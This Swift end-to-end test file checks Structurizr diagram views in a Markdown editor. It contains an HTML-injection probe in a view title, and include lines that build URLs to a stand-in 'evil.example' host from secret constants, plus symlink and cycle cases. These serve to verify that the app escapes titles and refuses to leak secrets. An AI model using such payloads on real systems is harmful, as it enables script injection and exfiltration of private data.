import XCTest

/// Blocks of Structurizr DSL (IVZH-365): the views of one text, and the list above the picture.
final class MarkdownStructurizrE2ETests: MarkdownTestCase {
    private func block(_ text: String, _ language: String = "structurizr") -> String { "```\(language)\n\(text)\n```\n" }
    private let evil = "<img src=x onerror=alert(1)>\u{202e}"
    private var shop: String {
        """
        workspace {
          model {
            ann = person "Ann"
            shop = softwareSystem "Shop" {
              web = container "Web"
            }
            ann -> web "Buys"
          }
          views {
            systemContext shop around {
              include *
            }
            container shop inside {
              include *
              title "\(evil)"
              default
            }
            custom other {
            }
          }
        }
        """
    }

    private let options = "[...document.querySelectorAll('.diagram select option')].map(o => o.textContent)"
    private let label = "document.querySelector('.diagram .sheet')?.getAttribute('aria-label') ?? 'none'"
    private let chosen = "document.querySelector('.diagram select').value"
    /// As a user does it.
    private func choose(_ number: Int) -> [String: Any] {
        eval("(s => { s.focus(); s.value = \(number); s.dispatchEvent(new Event('change', { bubbles: true })); return 1 })(document.querySelector('.diagram select'))", "x")
    }
    private func post(_ message: String) -> [String: Any] { eval("(webkit.messageHandlers.zn.postMessage('\(message)'), 1)", "x") }

    // AC-1, AC-17, FR-6, FR-24, FR-26, FR-27: the list, its texts, and what stays when the text changes.
    func testTheListOfViews() throws {
        let text = "top\n\n" + block(shop) + "\nend\n"
        let url = try file("a.md", text), before = try Data(contentsOf: url)
        let ann = (text as NSString).range(of: "\"Ann").location + 4
        let around = (text as NSString).range(of: "systemContext shop around {\n      include *\n    }\n")
        XCTAssertNotEqual(around.location, NSNotFound)
        let picture = "document.querySelector('.diagram img')"
        try launch([open(url), command("mode-split"), until(label, "Контейнеры"), eval(options, "options"), eval(chosen, "default"),
                    eval(label, "label"), eval("document.querySelector('.diagram select').getAttribute('aria-label')", "name"),
                    eval("document.querySelectorAll('main img:not(.sheet img)').length", "tags"),
                    choose(0), until(label, "Контекст системы"), eval(chosen, "chosen"),
                    eval("document.activeElement === document.querySelector('.diagram select')", "focus"),
                    // The text changes, and the choice does not.
                    ["op": "select", "range": [ann, 0]], eval("(globalThis.old = \(picture).src, 1)", "x"), ["op": "type", "text": "abel"],
                    until("\(picture).src !== old", "true"), eval(label, "typed"),
                    // An error of the text: the old picture stays, with nothing to choose from.
                    ["op": "type", "text": "\" \" \" \" \""], until("document.querySelector('.diagram .bad')?.innerText ?? ''", "Строка 3"),
                    eval("document.querySelector('.diagram .bad').innerText", "error"), eval(label, "outdated"),
                    eval("document.querySelector('.diagram select').disabled", "disabled"),
                    ["op": "action", "name": "undo:"], until("document.querySelector('.diagram .bad') === null", "true"), eval(label, "undone"),
                    // One that is not drawn stays in the list, without the picture of another one.
                    choose(2), until("document.querySelector('.diagram .bad')?.innerText ?? ''", "custom"),
                    eval("document.querySelector('.diagram .bad').innerText", "custom"), eval("document.querySelectorAll('.diagram img').length", "pictures"),
                    eval("\(options).length", "still"),
                    // Another mode and back.
                    choose(0), until(label, "Контекст системы"), command("mode-source"), pause(300), command("mode-split"),
                    until(label, "Контекст системы"), eval(chosen, "again"),
                    // The view is gone: the default one.
                    ["op": "select", "range": [around.location, around.length]], ["op": "type", "text": " "],
                    until(label, "Контейнеры"), eval(options, "less")])
        let shown = "<img src=x onerror=alert(1)>\\u{202e}"
        let all = try XCTUnwrap(JSONSerialization.jsonObject(with: Data(value("options").utf8)) as? [String])
        XCTAssertEqual(all, ["Контекст системы: Shop (around)", "Контейнеры: \(shown) (inside)", "Произвольный вид (other)"])
        XCTAssertEqual(try value("default"), "\"1\"")
        XCTAssertTrue(try value("label").contains("Контейнеры: "))
        XCTAssertEqual(try value("name"), "\"Вид диаграммы\"")
        XCTAssertEqual(try value("tags"), "0", "a title is not HTML")
        XCTAssertEqual(try value("chosen"), "\"0\"")
        XCTAssertEqual(try value("focus"), "true")
        for name in ["typed", "outdated", "undone"] { XCTAssertTrue(try value(name).contains("Контекст системы"), name) }
        XCTAssertTrue(try value("error").contains("person <name>"))
        XCTAssertEqual(try value("disabled"), "true")
        XCTAssertTrue(try value("custom").contains("Вид не поддерживается: custom"))
        XCTAssertEqual(try value("pictures"), "0")
        XCTAssertEqual(try value("still"), "3")
        XCTAssertEqual(try value("again"), "\"0\"")
        XCTAssertFalse(try value("less").contains("around"))
        XCTAssertEqual(try Data(contentsOf: url), before)
    }

    // A message of another request, or about a view that is not in the list, changes nothing.
    func testAMessageOfAnotherList() throws {
        let text = block(shop, "Structurizr-DSL"), url = try file("a.md", text)
        let asked = """
            (globalThis.sent = [], (h => { zn.old = zn.drawn; zn.drawn = (n, t, a) => { sent.push([n, t]); return zn.old(n, t, a); }; })(), 1)
            """
        let again = "matchMedia('(prefers-color-scheme: dark)').matches"
        // The system may be dark already, and then the other theme would change nothing.
        try launch([["op": "theme", "index": 1], open(url), command("mode-split"), until(label, "Контейнеры"), eval(asked, "x")]
                   + ["view 1 99 0", "view 1 0 0", "view 9 1 0", "view 1 1 3", "view 1 1 -1", "view 1 1", "view 1 1 0 0", "view x"].map(post)
                   + [["op": "theme", "index": 2], until(again, "true"), until("sent.length", "1"), pause(300), eval(label, "same"), eval("sent", "answers"),
                      post("view 1 2 0"), ["op": "theme", "index": 1], until(again, "false"), until(label, "Контекст системы")])
        XCTAssertTrue(try value("same").contains("Контейнеры"))
        XCTAssertEqual(try value("answers"), "[[1,2]]")
    }

    // FR-20, FR-21, FR-28: what is saved is the view that is seen, a click goes to its declaration, and the page does not jump.
    func testAChosenViewIsLikeAnyDiagram() throws {
        let text = (0..<30).map { "line \($0)\n\n" }.joined() + block(shop) + (0..<60).map { "\nafter \($0)\n" }.joined()
        let url = try file("a.md", text), top = "Math.round(document.querySelector('.diagram').getBoundingClientRect().top)"
        let click = """
            (i => { const r = i.getBoundingClientRect(), [x, y] = [r.left + r.width / 2, r.top + 45 * r.height / i.height];
              i.dispatchEvent(new MouseEvent('click', { clientX: x, clientY: y, bubbles: true })); return 1 })(document.querySelector('.diagram img'))
            """
        try launch([open(url), command("mode-split"), until(label, "none"),
                    eval("(document.querySelector('.diagram').scrollIntoView(), 1)", "x"), until(label, "Контейнеры"), pause(300), eval(top, "before"),
                    choose(0), until(label, "Контекст системы"), pause(300), eval(top, "after"),
                    command("test-save-to", path("saved.svg")), command("diagram-svg"),
                    until("document.getElementById('note').textContent", "сохранена"),
                    eval(click, "x"), pause(500), ["op": "dump", "path": path("clicked")]])
        XCTAssertEqual(try value("before"), try value("after"))
        let svg = try String(contentsOfFile: path("saved.svg"), encoding: .utf8)
        XCTAssertTrue(svg.contains("Ann") && svg.contains("Shop") && !svg.contains(">Web<"), svg)
        let dump = try XCTUnwrap(JSONSerialization.jsonObject(with: Data(contentsOf: root.appendingPathComponent("clicked"))) as? [String: Any])
        let tabs = (dump["windows"] as? [[String: Any]])?.first?["tabs"] as? [[String: Any]]
        let caret = try XCTUnwrap((tabs?.first?["selection"] as? [Int])?.first)
        let line = (text as NSString).substring(with: (text as NSString).lineRange(for: NSRange(location: caret, length: 0)))
        XCTAssertTrue(line.contains("person \"Ann\""), line)
    }

    private var formatted: [String: Any] { state("\"formatted\":true") }
    private func drawn(_ kind: String) -> [String: Any] { state("\"label\":\"\(kind)", timeout: 40) }
    private var sharp: [String: Any] { state("\"drawn\":1,", timeout: 40) }
    private func take(_ number: Int) -> [String: Any] { command("test-choose-view", "\(number)") }
    private func diagram(_ name: String) throws -> [String: Any] {
        try XCTUnwrap((json(name + ".md")["diagrams"] as? [[String: Any]])?.first, name)
    }
    private func large(_ want: String) -> [String: Any] {
        ["op": "pluginUntil", "name": "\(id)/test-large", "path": path("until-\(UUID().uuidString)"), "pattern": want, "timeout": 30]
    }
    /// The window has the picture of this view. Its name alone is in the list of views all the time.
    private func largeShows(_ kind: String) -> [String: Any] { large("{\"title\":\"\(kind)") }
    private func large(saved name: String) -> [String: Any] {
        ["op": "pluginUntil", "name": "\(id)/test-large", "path": path(name + ".large.json"), "pattern": "", "timeout": 10]
    }
    private func takeLarge(_ number: Int) -> [String: Any] { command("test-large-view", "\(number)") }

    // AC-18, FR-25…28: the view chosen in the formatted text stays through typing and modes, and is the one saved.
    func testTheViewChosenInTheText() throws {
        let text = "top\n\n" + block(shop) + "\nend\n", url = try file("a.md", text)
        let ann = (text as NSString).range(of: "\"Ann").location + 4
        try launch([open(url), command("mode-wysiwyg"), formatted, drawn("Контейнеры"), sharp, md("first"),
                    take(0), drawn("Контекст системы"), sharp, md("chosen"),
                    ["op": "select", "range": [ann, 0]], ["op": "type", "text": "abel"], pause(500), ["op": "select", "range": [0, 0]],
                    pause(500), sharp, md("typed"),
                    command("mode-split"), until(label, "Контекст системы"), eval(chosen, "split"),
                    command("mode-source"), pause(300), command("mode-wysiwyg"), formatted, drawn("Контекст системы"), sharp, md("again"),
                    command("diagram-view"), pause(200), md("keyboard"),
                    command("test-save-to", path("saved.svg")), command("diagram-svg"), uiUntil("toolbar", has: "Картинка сохранена"),
                    command("diagram-copy"), uiUntil("toolbar", has: "Картинка скопирована")])
        let first = try diagram("first"), after = try diagram("chosen")
        XCTAssertEqual(first["views"] as? [String], ["Контекст системы: Shop (around)", "Контейнеры: <img src=x onerror=alert(1)>\\u{202e} (inside)", "Произвольный вид (other)"])
        XCTAssertEqual(first["view"] as? Int, 1)
        XCTAssertEqual(first["list"] as? String, "Вид диаграммы")
        for name in ["chosen", "typed", "again"] { XCTAssertEqual(try diagram(name)["view"] as? Int, 0, name) }
        XCTAssertEqual(try XCTUnwrap(first["top"] as? Double), try XCTUnwrap(after["top"] as? Double), "the picture starts where it did")
        XCTAssertGreaterThan(try XCTUnwrap(after["top"] as? Double), 0, "under the list")
        XCTAssertEqual(try value("split"), "\"0\"")
        XCTAssertEqual(try diagram("keyboard")["keyboard"] as? Bool, true)
        let svg = try String(contentsOfFile: path("saved.svg"), encoding: .utf8)
        XCTAssertTrue(svg.contains("Ann") && !svg.contains(">Web<"), svg)
        XCTAssertEqual(try String(contentsOf: url, encoding: .utf8), text, "the choice is not written")
    }

    // FR-25, FR-27: one choice for the page and the formatted text; a view that is not drawn keeps the list.
    func testOneChoiceForThePageAndTheText() throws {
        let url = try file("a.md", "top\n\n" + block(shop) + "\nend\n")
        try launch([open(url), command("mode-split"), until(label, "Контейнеры"), choose(0), until(label, "Контекст системы"),
                    command("mode-wysiwyg"), formatted, drawn("Контекст системы"), sharp, md("carried"),
                    take(2), state("Вид не поддерживается: custom", timeout: 40), md("custom"),
                    take(1), drawn("Контейнеры"), sharp, md("back"),
                    command("mode-split"), until(label, "Контейнеры"), eval(chosen, "page")])
        XCTAssertEqual(try diagram("carried")["view"] as? Int, 0)
        let custom = try diagram("custom")
        XCTAssertEqual(custom["view"] as? Int, 2)
        XCTAssertEqual(custom["picture"] as? Bool, false, "not the picture of another view")
        XCTAssertEqual((custom["views"] as? [String])?.count, 3)
        XCTAssertEqual(try diagram("back")["view"] as? Int, 1)
        XCTAssertEqual(try value("page"), "\"1\"")
    }

    // FR-25…28: the large window has the same list and the same choice.
    func testTheListOfTheLargeWindow() throws {
        let url = try file("a.md", "top\n\n" + block(shop) + "\nend\n")
        try launch([open(url), command("mode-split"), until(label, "Контейнеры"), choose(0), until(label, "Контекст системы"),
                    command("diagram-open"), largeShows("Контекст системы"), large(saved: "open"),
                    command("test-large-key", "cmd l"), pause(200), large(saved: "keyboard"),
                    command("test-large-key", "cmd ="), command("test-large-key", "cmd ="), command("test-large-key", "cmd ="),
                    takeLarge(2), large("\"size\":[0,0]"), large(saved: "custom"),
                    until("document.querySelector('.diagram .bad')?.innerText ?? ''", "custom"), eval(chosen, "custom"),
                    takeLarge(1), largeShows("Контейнеры"), large(saved: "containers"), until(label, "Контейнеры"), eval(chosen, "containers"),
                    // Chosen on the page: the window follows.
                    choose(0), largeShows("Контекст системы"), large(saved: "follows"),
                    command("test-large-key", "escape"), command("mode-wysiwyg"), formatted, drawn("Контекст системы"), sharp,
                    command("diagram-open"), large("\"open\":true"), large(saved: "text"),
                    takeLarge(1), largeShows("Контейнеры"), drawn("Контейнеры"), sharp, md("text")])
        let open = try json("open.large.json")
        XCTAssertEqual(open["view"] as? Int, 0)
        XCTAssertEqual((open["views"] as? [String])?.count, 3)
        XCTAssertEqual(open["list"] as? String, "Вид диаграммы")
        XCTAssertEqual(try json("keyboard.large.json")["keyboard"] as? Bool, true)
        let custom = try json("custom.large.json")
        XCTAssertEqual(custom["view"] as? Int, 2)
        XCTAssertTrue(try XCTUnwrap(custom["title"] as? String).contains("custom") || (custom["title"] as? String)?.contains("Произвольный") == true)
        XCTAssertEqual(try value("custom"), "\"2\"")
        XCTAssertLessThanOrEqual(try XCTUnwrap(json("containers.large.json")["zoom"] as? Double), 1, "fitted to the new view")
        XCTAssertEqual(try value("containers"), "\"1\"")
        XCTAssertEqual(try json("follows.large.json")["view"] as? Int, 0)
        XCTAssertEqual(try json("text.large.json")["view"] as? Int, 0)
        XCTAssertEqual(try diagram("text")["view"] as? Int, 1)
    }

    // AC-5: all views of a text, in the formatted text, in the large window and on the page. One view has no list.
    func testTwentyFiveViews() throws {
        let views = (1...25).map { "    systemLandscape v\($0) {\n      include *\n      title \"T\($0).\"\n    }\n" }.joined()
        let many = "workspace {\n  model {\n    person Ann\n  }\n  views {\n\(views)  }\n}"
        let url = try file("a.md", "top\n\n" + block(many) + "\nend\n")
        var steps: [[String: Any]] = [open(url), command("mode-wysiwyg"), formatted, drawn("Ландшафт систем: T1."), md("all")]
        for number in 1..<25 { steps += [take(number), drawn("Ландшафт систем: T\(number + 1).")] }
        steps += [sharp, command("diagram-open"), large("T25."), takeLarge(0), large("T1."), takeLarge(24), large("T25."),
                  large(saved: "large"), command("test-large-key", "escape"),
                  command("mode-split"), until(label, "T25."), eval("\(options).length", "count"), choose(12), until(label, "T13.")]
        try launch(steps)
        XCTAssertEqual((try diagram("all")["views"] as? [String])?.count, 25)
        XCTAssertEqual((try json("large.large.json")["views"] as? [String])?.count, 25)
        XCTAssertEqual(try value("count"), "25")

        let one = "workspace {\n  model {\n    person A\n  }\n  views {\n    systemLandscape {\n      include *\n    }\n  }\n}"
        try launch([open(try file("b.md", "top\n\n" + block(one) + "\nend\n")), command("mode-wysiwyg"), formatted, sharp, md("one"),
                    command("diagram-open"), large("\"open\":true"), large(saved: "one")])
        XCTAssertEqual(try diagram("one")["views"] as? [String], [])
        XCTAssertEqual(try diagram("one")["top"] as? Double, 0)
        XCTAssertEqual(try json("one.large.json")["views"] as? [String], [])
    }

    // IVZH-424: the same text is asked again, and the page does not show it yet. A choice from the list that is there counts.
    func testAChoiceBeforeTheSameListIsShownAgain() throws {
        let hold = "(() => { globalThis.drawn = zn.drawn; globalThis.held = []; zn.drawn = (...a) => held.push(a); return 1; })()"
        let select = "(() => { const s = document.querySelector('.diagram select'); s.value = 0; s.dispatchEvent(new Event('change', { bubbles: true })); zn.drawn = drawn; held.forEach((a) => drawn(...a)); return 1; })()"
        // The other theme asks for every picture anew.
        try launch([["op": "theme", "index": 1], open(try file("a.md", block(shop))), command("mode-split"),
                    until("matchMedia('(prefers-color-scheme: dark)').matches", "false"), until(label, "Контейнеры"), pause(500),
                    eval(hold, "x"), ["op": "theme", "index": 2], until("held.length > 0", "true"),
                    eval(select, "x"), until(label, "Контекст системы"), eval(chosen, "chosen")])
        XCTAssertEqual(try value("chosen"), #""0""#)
    }

    // FR-6: a view that takes too long is stopped alone. The list stays, whether the view was chosen or is the first one.
    func testASlowViewLeavesTheList() throws {
        let dsl = try String(contentsOf: packageRoot.appendingPathComponent("plugins/markdown/tests/structurizr/slow-first-view.dsl"), encoding: .utf8)
        let stopped = "document.querySelector('.diagram .bad')?.innerText ?? ''"
        let state = "[document.querySelectorAll('.diagram option').length, \(chosen), document.querySelector('.diagram select').disabled, document.querySelectorAll('.diagram img').length]"
        try launch([["op": "theme", "index": 1], open(try file("a.md", block(dsl))), command("mode-split"), until(stopped, "дольше 10 секунд", timeout: 30), eval(state, "first"),
                    choose(1), until(label, "Контекст системы"), eval(state, "small"),
                    // Its answer is remembered, so the other theme makes it slow again.
                    ["op": "theme", "index": 2], until("matchMedia('(prefers-color-scheme: dark)').matches", "true"), pause(500),
                    choose(0), until(stopped, "дольше 10 секунд", timeout: 30), eval(state, "chosen"),
                    choose(1), until("(\(label)) + document.querySelectorAll('.diagram .bad').length", "Контекст системы: System 00")])
        XCTAssertEqual(try value("first"), "[2,\"0\",false,0]")
        XCTAssertEqual(try value("small"), "[2,\"1\",false,1]")
        XCTAssertEqual(try value("chosen"), "[2,\"0\",false,0]")
    }

    // AC-7, FR-6, FR-16: views that nobody has described, one view without a list, warnings under a picture.
    func testOtherTexts() throws {
        let made = "workspace {\n  model {\n    softwareSystem A {\n      container B\n    }\n  }\n}"
        let one = "workspace {\n  model {\n    !script groovy {\n    }\n    person A\n  }\n  views {\n    systemLandscape {\n      include *\n    }\n  }\n}"
        let text = [block(made), block(one), block("a -> b"), block("workspace {\n  model {\n  }\n}")].joined(separator: "\n")
        let all = "[...document.querySelectorAll('.diagram')]"
        try launch([open(try file("a.md", text)), command("mode-split"),
                    until("\(all).map(d => d.querySelector('img') ? 'image' : d.querySelector('.bad') ? 'error' : '')", "[\"image\",\"image\",\"error\",\"error\"]"),
                    eval("\(all).map(d => [...d.querySelectorAll('option')].map(o => o.textContent))", "lists"),
                    eval("\(all).map(d => d.querySelector('figcaption, .bad')?.innerText ?? '')", "texts")])
        let lists = try value("lists")
        XCTAssertEqual(lists, #"[["Ландшафт систем — создан автоматически","Контекст системы: A — создан автоматически","Контейнеры: A — создан автоматически"],[],[],[]]"#)
        let texts = try value("texts")
        for part in ["Модель может быть неполной: команды в строках 3 не выполнены", "Строка 1 диаграммы: Текст должен начинаться с workspace", "Нечего показывать"] {
            XCTAssertTrue(texts.contains(part), texts)
        }
    }

    // AC-6, AC-8, AC-14, FR-6, FR-7: steps, instances in nodes, a filtered view without the one it is taken from, and a click on an instance.
    func testStepsAndDeployment() throws {
        let dsl = """
            workspace {
              model {
                a = softwareSystem "Shop" "" "Ours"
                b = softwareSystem "Bank"
                a -> b "Pays"
                deploymentEnvironment "Live" {
                  deploymentNode "Server" "" "Linux" "" 4 {
                    instanceOf a {
                      healthCheck "Up" "https://example.com"
                    }
                  }
                }
              }
              views {
                deployment * "Live" live {
                  include *
                }
                dynamic * steps {
                  a -> b
                  b -> a "Answers"
                }
                systemLandscape all {
                  include *
                }
                filtered all include "Ours" ours
              }
            }
            """
        let text = "top\n\n" + block(dsl)
        let click = """
            (i => { const r = i.getBoundingClientRect(), [x, y] = [r.left + r.width / 2, r.top + 70 * r.height / i.height];
              i.dispatchEvent(new MouseEvent('click', { clientX: x, clientY: y, bubbles: true })); return 1 })(document.querySelector('.diagram img'))
            """
        func save(_ name: String) -> [[String: Any]] {
            [command("test-save-to", path(name)), command("diagram-svg"), until("document.getElementById('note').textContent", "сохранена"),
             eval("(document.getElementById('note').textContent = '', 1)", "x")]
        }
        // In parts: one expression of this length takes the compiler too long.
        var ops: [[String: Any]] = [open(try file("a.md", text)), command("mode-split"), until(label, "Live"), eval(options, "options")]
        ops.append(eval("document.querySelectorAll('.diagram figcaption, .diagram .bad').length", "remarks"))
        ops += save("live.svg")
        ops += [choose(1), until(label, "Динамика")]
        ops += save("steps.svg")
        ops += [choose(2), until(label, "По тегам")]
        ops += save("ours.svg")
        ops += [choose(0), until(label, "Live"), eval(click, "x"), pause(500)]
        ops.append(["op": "dump", "path": path("clicked")])
        try launch(ops)
        let all = try value("options")
        XCTAssertTrue(all.contains("(live)") && all.contains("(steps)") && all.contains("(ours)") && !all.contains("(all)"), all)
        XCTAssertEqual(try value("remarks"), "0")
        func svg(_ name: String) throws -> String { try String(contentsOfFile: path(name), encoding: .utf8) }
        let (live, steps, ours) = (try svg("live.svg"), try svg("steps.svg"), try svg("ours.svg"))
        for part in [">Server x4<", ">[Deployment Node: Linux]<", ">Shop<"] { XCTAssertTrue(live.contains(part), part) }
        for part in [">1: Pays<", ">2: Answers<"] { XCTAssertTrue(steps.contains(part), part) }
        XCTAssertTrue(ours.contains(">Shop<") && !ours.contains(">Bank<"), ours)
        let dump = try XCTUnwrap(JSONSerialization.jsonObject(with: Data(contentsOf: root.appendingPathComponent("clicked"))) as? [String: Any])
        let tabs = (dump["windows"] as? [[String: Any]])?.first?["tabs"] as? [[String: Any]]
        let caret = try XCTUnwrap((tabs?.first?["selection"] as? [Int])?.first)
        let line = (text as NSString).substring(with: (text as NSString).lineRange(for: NSRange(location: caret, length: 0)))
        XCTAssertTrue(line.contains("instanceOf a"), line)
    }

    private var annAt: (String) -> Int { { ($0 as NSString).range(of: "\"Ann").location + 4 } }
    private var shopText: String { "top\n\n" + block(shop) + "\nend\n" }
    /// The source mode: a name in the block gets more letters.
    private func editInSource(_ text: String) -> [[String: Any]] {
        [command("mode-source"), pause(300), ["op": "select", "range": [annAt(text), 0]], ["op": "type", "text": "abel"],
         ["op": "select", "range": [0, 0]], pause(300)]
    }

    // FR-26: what nobody has asked a picture for while the text changed keeps its choice.
    func testAChoiceOfTheTextStaysThroughTheSource() throws {
        try launch([open(try file("a.md", shopText)), command("mode-wysiwyg"), formatted, drawn("Контейнеры"), sharp,
                    take(0), drawn("Контекст системы"), sharp] + editInSource(shopText)
            + [command("mode-wysiwyg"), formatted, sharp, pause(1000), md("again")])
        XCTAssertEqual(try diagram("again")["view"] as? Int, 0)
    }

    func testAChoiceOfThePageStaysThroughTheSource() throws {
        try launch([open(try file("a.md", shopText)), command("mode-split"), until(label, "Контейнеры"), choose(0),
                    until(label, "Контекст системы")] + editInSource(shopText)
            + [command("mode-wysiwyg"), formatted, sharp, pause(500), md("again")])
        XCTAssertEqual(try diagram("again")["view"] as? Int, 0)
    }

    func testTheSecondOfTwoSameBlocksKeepsItsChoice() throws {
        let tiny = "workspace {\n model {\n  a = person \"Ann\"\n }\n views {\n  systemLandscape one {\n   include *\n  }\n  systemLandscape two {\n   include *\n  }\n }\n}"
        let text = block(tiny) + "\n" + block(tiny) + "\nend\n", url = try file("a.md", text)
        let all = "[...document.querySelectorAll('.diagram select')].map(s => s.value).join()"
        let second = eval("(s => { s.value = 1; s.dispatchEvent(new Event('change', { bubbles: true })); return 1 })(document.querySelectorAll('.diagram')[1].querySelector('select'))", "x")
        try launch([open(url), command("mode-split"), until(all, "0,0"), second, until(all, "0,1"), pause(300),
                    ["op": "select", "range": [annAt(text), 0]], ["op": "type", "text": "abel"], pause(1000),
                    ["op": "select", "range": [(text as NSString).length, 0]], eval(all, "split"),
                    command("mode-wysiwyg"), formatted, pause(3000), md("again")])
        let shown = try XCTUnwrap(json("again.md")["diagrams"] as? [[String: Any]])
        XCTAssertEqual(try value("split"), "\"0,1\"")
        XCTAssertEqual(shown.map { $0["view"] as? Int }, [0, 1])
    }

    // The page has the same text as before and does not ask by itself.
    func testThePageSeesAChoiceMadeWhileItsTextWasAnother() throws {
        try launch([open(try file("a.md", shopText)), command("mode-split"), until(label, "Контейнеры"), command("mode-wysiwyg"),
                    formatted, drawn("Контейнеры"), sharp, ["op": "select", "range": [annAt(shopText), 0]], ["op": "type", "text": "x"],
                    pause(1500), take(0), drawn("Контекст системы"), pause(300), ["op": "select", "range": [annAt(shopText), 1]],
                    ["op": "action", "name": "delete:"], pause(1500), ["op": "select", "range": [0, 0]], pause(700), sharp, md("chosen"),
                    command("mode-split"), until(label, "Контекст системы"), eval(chosen, "page")])
        XCTAssertEqual(try diagram("chosen")["view"] as? Int, 0)
        XCTAssertEqual(try value("page"), "\"0\"")
    }

    // MARK: !include (IVZH-369)

    private let shown = "[...document.querySelectorAll('.diagram')].map(d => d.querySelector('img') ? 'image' : d.querySelector('.bad') ? 'error' : '')"
    private let words = "document.querySelector('main').innerText"
    /// What waits for the user, and the names on its buttons.
    private let asked = """
        [...document.querySelectorAll('.diagram .bad')].map(d => [...d.querySelectorAll('code')].map(c => c.innerText).join(' ') + ' | '
          + [...d.querySelectorAll('button')].map(b => b.innerText).join(' ')).join('; ')
        """
    private var press: [String: Any] { eval("(document.querySelector('.diagram .bad button').click(), 1)", "x") }
    private func web(_ address: String, _ kind: String, _ text: String) -> [String: Any] { command("test-web", "\(address)\n\(kind)\n\(text)") }
    private func requests(_ name: String) throws -> [String] { try XCTUnwrap(json(name + ".md")["requests"] as? [String]) }
    private func texts(_ name: String) throws -> [String] { try XCTUnwrap(diagram(name)["texts"] as? [String]) }
    private func folder(_ name: String) throws {
        try FileManager.default.createDirectory(at: root.appendingPathComponent(name), withIntermediateDirectories: true)
    }
    private func model(_ lines: String) -> String { "workspace {\nmodel {\n\(lines)\n}\nviews {\nsystemLandscape all {\ninclude *\n}\n}\n}" }
    private let far = "https://example.com/x/far.dsl", moved = "https://example.org/moved.dsl"

    /// A folder of the document, a folder next to it, and an address.
    private func parts() throws -> String {
        try folder("doc/parts/later")
        try folder("shared")
        _ = try file("doc/parts/ann.dsl", "ann = person \"Ann\"")
        _ = try file("doc/parts/later/bob.dsl", "bob = person \"Bob\"\n!include ../../knows.dsl")
        _ = try file("doc/parts/.hidden.dsl", "wrong")
        _ = try file("doc/knows.dsl", "ann -> bob \"Knows\"")
        _ = try file("shared/shop.dsl", "shop = softwareSystem \"Shop\"")
        return "top\n\n" + block(model("!const PARTS parts\n!include ${PARTS}\n!include ../shared\n!include \(far)")) + "\nend\n"
    }

    // AC-12, FR-16, FR-17: the folder of the document at once, another one and an address after an answer about each.
    // The page and the large window.
    func testIncludesInTheSplit() throws {
        let text = try parts(), url = try file("doc/a.md", text)
        var ops: [[String: Any]] = [open(url), web(far, "moved", moved), web(moved, "text", "farther = softwareSystem \"Far\"")]
        ops += [command("mode-split"), until(asked, "Разрешить", timeout: 40), eval(asked, "folder"), pause(500), md("folder")]
        ops += [press, until(asked, "\(far) | Загрузить"), pause(1200), md("address")]
        // The server names another address: this is a new question.
        ops += [press, until(asked, "\(moved) | Загрузить"), pause(1200), md("moved")]
        ops += [press, until(label, "Ландшафт систем"), md("drawn")]
        ops += [command("test-save-to", path("page.svg")), command("diagram-svg"), until("document.getElementById('note').textContent", "сохранена")]
        ops += [command("diagram-open"), large("Ландшафт систем"), large(saved: "open"), command("test-large-key", "escape")]
        // Another tab has to be asked again.
        ops += [open(try file("doc/b.md", text)), command("mode-split"), until(asked, "Разрешить"), eval(asked, "other")]
        try launch(ops)
        let question = try value("folder")
        XCTAssertTrue(question.contains("/shared/ \(far) | Разрешить Загрузить") && !question.contains("parts"), question)
        XCTAssertEqual(try requests("folder"), [])
        XCTAssertEqual(try requests("address"), [])
        XCTAssertEqual(try requests("moved"), [far])
        XCTAssertEqual(try requests("drawn"), [far, moved])
        let svg = try String(contentsOfFile: path("page.svg"), encoding: .utf8)
        for name in [">Ann<", ">Bob<", ">Knows<", ">Shop<", ">Far<"] { XCTAssertTrue(svg.contains(name), name) }
        let size = try XCTUnwrap(json("open.large.json")["size"] as? [Double])
        XCTAssertGreaterThan(size.min() ?? 0, 0, "the large window has the picture")
        XCTAssertTrue(try value("other").contains("/shared/ \(far) | Разрешить Загрузить"))
        XCTAssertEqual(try String(contentsOf: url, encoding: .utf8), text)
    }

    // The same in the formatted text, with the large window opened from there.
    func testIncludesInTheText() throws {
        let text = try parts(), url = try file("doc/a.md", text)
        let button = command("test-press-diagram", "0")
        var ops: [[String: Any]] = [open(url), web(far, "text", "farther = softwareSystem \"Far\""), command("mode-wysiwyg"), formatted]
        ops += [state("[Разрешить]", timeout: 40), pause(500), md("folder"), button, state("[Загрузить]", timeout: 40), pause(1200), md("address")]
        ops += [button, drawn("Ландшафт систем"), sharp, md("drawn")]
        ops += [command("diagram-open"), large("Ландшафт систем"), large(saved: "open"), command("test-large-key", "escape")]
        ops += [command("test-save-to", path("text.svg")), command("diagram-svg"), uiUntil("toolbar", has: "Картинка сохранена")]
        try launch(ops)
        XCTAssertTrue(try texts("folder").contains { $0.hasSuffix("/shared/") })
        XCTAssertTrue(try texts("address").contains(far))
        XCTAssertEqual(try requests("address"), [])
        XCTAssertEqual(try requests("drawn"), [far])
        let svg = try String(contentsOfFile: path("text.svg"), encoding: .utf8)
        for name in [">Ann<", ">Bob<", ">Shop<", ">Far<"] { XCTAssertTrue(svg.contains(name), name) }
        XCTAssertGreaterThan(try XCTUnwrap(json("open.large.json")["size"] as? [Double]).min() ?? 0, 0)
        XCTAssertEqual(try String(contentsOf: url, encoding: .utf8), text)
    }

    // FR-21, AC-13: a file sends nothing anywhere, and what is wrong is said with its place. Nothing is drawn in part.
    func testIncludesThatAreRefused() throws {
        let server = try CountingServer()
        let trap = "http://127.0.0.1:\(server.port)", evil = "https://evil.example"
        try folder("doc/links")
        _ = try file("secret.dsl", "person \"Secret\"")
        _ = try file("doc/key.dsl", "!const KEY secret\n!var NAME secret")
        _ = try file("doc/uses.dsl", "\n!include \(evil)/${OWN}")
        _ = try file("doc/one.dsl", "!include two.dsl")
        _ = try file("doc/two.dsl", "\n!include one.dsl")
        _ = try file("doc/links/a.dsl", "person \"Partial\"")
        try FileManager.default.createSymbolicLink(atPath: path("doc/links/b.dsl"), withDestinationPath: path("secret.dsl"))
        let built = "Адрес собран из подключённого файла, znotes его не загружает: \(evil)/secret"
        let cases: [(String, String)] = [
            ("!include \(trap)/a.dsl", "Строка 3 диаграммы: znotes загружает только адреса https с именем сервера: \(trap)/a.dsl"),
            ("!include key.dsl\n!include \(evil)/${KEY}", "Строка 4 диаграммы: \(built)"),
            ("!include key.dsl\n!const A \"${KEY}\"\n!include \(evil)/${A}", "Строка 5 диаграммы: \(built)"),
            ("!var NAME own\n!include key.dsl\n!include \(evil)/${NAME}", "Строка 5 диаграммы: \(built)"),
            ("!const OWN secret\n!include uses.dsl", "Строка 4 диаграммы: uses.dsl:2: \(built)"),
